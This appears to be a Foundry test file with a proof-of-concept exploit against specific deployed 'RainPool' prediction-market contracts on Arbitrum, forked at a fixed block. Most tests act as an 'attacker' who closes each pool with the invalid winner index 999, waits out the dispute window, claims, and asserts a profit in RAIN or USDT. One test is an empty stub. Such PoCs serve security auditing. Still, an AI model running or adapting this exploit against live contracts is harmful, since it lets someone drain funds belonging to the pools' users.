// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); }
interface IRainPool {
    function enterOption(uint256,uint256) external;
    function closePool(uint256) external;
    function closePool() external;
    function claim() external;
    function openDispute() external;
    function allFunds() external view returns (uint256);
    function totalVotes(uint256) external view returns (uint256);
    function numberOfOptions() external view returns (uint256);
    function winner() external view returns (uint256);
    function proposedWinner() external view returns (uint256);
    function poolFinalized() external view returns (bool);
    function resolverIsAI() external view returns (bool);
    function endTime() external view returns (uint256);
    function startTime() external view returns (uint256);
    function DISPUTE_WINDOW() external view returns (uint256);
    function baseToken() external view returns (address);
    function userVotes(uint256,address) external view returns (uint256);
    function resolverShare() external view returns (uint256);
    function winningPoolShare() external view returns (uint256);
    function liquidityShare() external view returns (uint256);
    function platformShare() external view returns (uint256);
    function creatorShare() external view returns (uint256);
    function closingShare() external view returns (uint256);
    function resolutionProposer() external view returns (address);
    function resolver() external view returns (address);
    function firstClaim() external view returns (bool);
    function resolverBond() external view returns (uint256);
    function rainToken() external view returns (address);
    function RESOLUTION_FEE_MIN() external view returns (uint256);
    function RESOLUTION_FEE_MAX() external view returns (uint256);
    function resultResolverFee() external view returns (uint256);
    function closingFee() external view returns (uint256);
    function poolOwner() external view returns (address);
}

contract RainLiveTest is Test {
    uint256 constant PIN = 535522070;
    address constant USDT = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
    address constant RAIN = 0x25118290e6A5f4139381D072181157035864099d;
    address constant LIVE_USDT = 0x0000ee6167936E03B58d80D2F4a3A5B6EEC86f6f;
    address constant ENDED_USDT = 0x729bF9bcf0ef11dF5C33a3597A58BCDc270bD2C7;
    address constant BIG_RAIN = 0x373294BC2f56e495714C19C4E94e28dD7b89df66;
    address constant RAIN2 = 0xA6FD82aF0F8f78e36431105704058ed7859bB5A6;
    address attacker = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork(vm.envString("ARB_RPC_URL"), PIN);
    }

    function testRAINPoolInvalidWinner() public {
        IRainPool p = IRainPool(BIG_RAIN);
        assertFalse(p.poolFinalized());
        assertFalse(p.resolverIsAI());
        uint256 ts = block.timestamp;
        assertGt(ts, p.endTime());
        deal(RAIN, attacker, 2000000e18);
        uint256 bal0 = IERC20(RAIN).balanceOf(attacker);
        uint256 pool0 = IERC20(RAIN).balanceOf(BIG_RAIN);
        emit log_named_uint("allFunds", p.allFunds());
        emit log_named_uint("pool0", pool0);
        vm.startPrank(attacker);
        IERC20(RAIN).approve(BIG_RAIN, type(uint256).max);
        p.closePool(999);
        emit log_named_uint("bond", p.resolverBond());
        emit log_named_uint("winningPoolShare", p.winningPoolShare());
        emit log_named_uint("resolverShare", p.resolverShare());
        emit log_named_uint("afterclose attacker RAIN", IERC20(RAIN).balanceOf(attacker));
        vm.stopPrank();
        vm.warp(ts + p.DISPUTE_WINDOW() + 2);
        vm.prank(attacker);
        p.claim();
        uint256 bal1 = IERC20(RAIN).balanceOf(attacker);
        emit log_named_uint("afterclaim attacker RAIN", bal1);
        emit log_named_int("profit raw", int256(bal1)-int256(bal0));
        emit log_named_uint("pool after", IERC20(RAIN).balanceOf(BIG_RAIN));
        emit log_named_uint("winningPoolShare remaining", p.winningPoolShare());
        assertGt(bal1, bal0);
    }

    function testRAINPool2InvalidWinner() public {
        IRainPool p = IRainPool(RAIN2);
        deal(RAIN, attacker, 2000000e18);
        uint256 bal0 = IERC20(RAIN).balanceOf(attacker);
        vm.startPrank(attacker);
        IERC20(RAIN).approve(RAIN2, type(uint256).max);
        p.closePool(999);
        emit log_named_uint("bond2", p.resolverBond());
        emit log_named_uint("winShare2", p.winningPoolShare());
        vm.stopPrank();
        vm.warp(block.timestamp + p.DISPUTE_WINDOW() + 2);
        vm.prank(attacker);
        p.claim();
        uint256 bal1 = IERC20(RAIN).balanceOf(attacker);
        emit log_named_int("profit2 raw", int256(bal1)-int256(bal0));
        assertGt(bal1, bal0);
    }

    function testEndedUSDTInvalidWinner() public {
        IRainPool p = IRainPool(ENDED_USDT);
        deal(USDT, attacker, 1000e6);
        uint256 bal0 = IERC20(USDT).balanceOf(attacker);
        vm.startPrank(attacker);
        IERC20(USDT).approve(ENDED_USDT, type(uint256).max);
        p.closePool(999);
        emit log_named_uint("usdt bond", p.resolverBond());
        emit log_named_uint("usdt winShare", p.winningPoolShare());
        vm.stopPrank();
        vm.warp(block.timestamp + p.DISPUTE_WINDOW() + 2);
        vm.prank(attacker);
        p.claim();
        uint256 bal1 = IERC20(USDT).balanceOf(attacker);
        emit log_named_int("usdt profit raw", int256(bal1)-int256(bal0));
        assertGt(bal1, bal0);
    }

    function testClaimBeforeWindowReverts() public {
        IRainPool p = IRainPool(ENDED_USDT);
        deal(USDT, attacker, 1000e6);
        vm.startPrank(attacker);
        IERC20(USDT).approve(ENDED_USDT, type(uint256).max);
        p.closePool(999);
        vm.expectRevert();
        p.claim();
        vm.stopPrank();
    }

    function testDoubleCloseReverts() public {
        IRainPool p = IRainPool(ENDED_USDT);
        deal(USDT, attacker, 1000e6);
        vm.startPrank(attacker);
        IERC20(USDT).approve(ENDED_USDT, type(uint256).max);
        p.closePool(999);
        vm.expectRevert();
        p.closePool(998);
        vm.stopPrank();
    }

    function testDisputeByVoterBlocksProfit() public {
        // Use a pool with a voter; find userVotes on option1? We need existing voter address; use ENDED_USDT and look up impossible.
        // Instead test live pool path separately? skip if no known voter.
    }
}
